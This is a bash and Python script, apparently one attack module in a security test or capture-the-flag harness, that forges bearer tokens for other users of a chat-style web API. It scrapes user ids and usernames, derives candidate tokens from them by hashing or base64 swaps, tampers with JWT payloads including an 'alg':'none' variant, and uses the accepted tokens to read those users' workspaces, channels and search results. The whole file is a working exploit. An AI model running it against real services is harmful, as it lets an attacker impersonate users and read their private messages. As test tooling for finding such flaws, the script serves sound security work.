#!/usr/bin/env bash
# Attack: forge a token for another user.
#
# A bearer token must be an unguessable random string. Two common mistakes make
# it forgeable: (1) the token is derived from public data (the user id or the
# username), and (2) the token is a readable structure such as a JWT or
# base64 JSON whose user id can be changed (unsigned, or "alg":"none"). The
# outsider looks at its own token to learn the format, builds candidate tokens
# for every other user, and keeps the ones /api/auth/me accepts. With such a
# token it reads that user's channels.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider); me=$(my_id "$t")
myname=$(api "$t" GET /api/auth/me | python3 -c 'import sys,json
try: print(json.load(sys.stdin)["user"]["username"])
except Exception: print("")')
# "id username" for every other user the API will show
users=$(recon "$t" | python3 -c '
import sys, json
seen = set()
def walk(o):
    if isinstance(o, dict):
        if "username" in o and "id" in o and o["id"] not in seen:
            seen.add(o["id"]); print(o["id"], o["username"])
        for v in o.values(): walk(v)
    elif isinstance(o, list):
        for x in o: walk(x)
for line in sys.stdin:
    try: walk(json.loads(line))
    except Exception: pass')
cands=$(python3 - "$t" "$me" "$myname" <<PY
import base64, hashlib, json, sys
tok, me, myname = sys.argv[1], sys.argv[2], sys.argv[3]
users = [l.split(None, 1) for l in """$users""".splitlines() if l.strip()]
def b64d(s):
    try: return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
    except Exception: return None
def b64e(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")
out = []
for uid, name in users:
    if str(uid) == str(me): continue
    # (1) tokens derived from public data, only if my own token follows the pattern
    for mine, theirs in ((me, uid), (myname, name)):
        variants = {
            "plain": (str(mine), str(theirs)),
            "md5": (hashlib.md5(str(mine).encode()).hexdigest(), hashlib.md5(str(theirs).encode()).hexdigest()),
            "sha1": (hashlib.sha1(str(mine).encode()).hexdigest(), hashlib.sha1(str(theirs).encode()).hexdigest()),
            "sha256": (hashlib.sha256(str(mine).encode()).hexdigest(), hashlib.sha256(str(theirs).encode()).hexdigest()),
            "b64": (b64e(str(mine).encode()), b64e(str(theirs).encode())),
        }
        for a, b in variants.values():
            if a and a in tok: out.append(tok.replace(a, b))
    # (2) structured tokens: swap the user id inside any JSON part
    parts = tok.split(".")
    for i, p in enumerate(parts):
        raw = b64d(p)
        try: obj = json.loads(raw)
        except Exception: continue
        if not isinstance(obj, dict): continue
        new = dict(obj); hit = False
        for k, v in obj.items():
            if str(v) == str(me): new[k] = type(v)(uid) if isinstance(v, int) and str(uid).isdigit() else uid; hit = True
            if str(v) == str(myname): new[k] = name; hit = True
        if not hit: continue
        q = parts[:]; q[i] = b64e(json.dumps(new, separators=(",", ":")).encode())
        out.append(".".join(q))                        # signature left as it was
        if len(parts) == 3:                            # JWT: also try alg none
            q0 = q[:]; q0[0] = b64e(b'{"alg":"none","typ":"JWT"}'); q0[2] = ""
            out.append(".".join(q0))
print("\n".join(dict.fromkeys(out)))
PY
)
for f in $cands; do
  case "$(api "$f" GET /api/auth/me)" in *'"username"'*) ;; *) continue;; esac   # accepted?
  api "$f" GET /api/workspaces
  for c in $(channel_ids "$t"); do read_channel "$f" "$c"; done
  pages "$f" "/api/search?q=FLAG"
done | flags
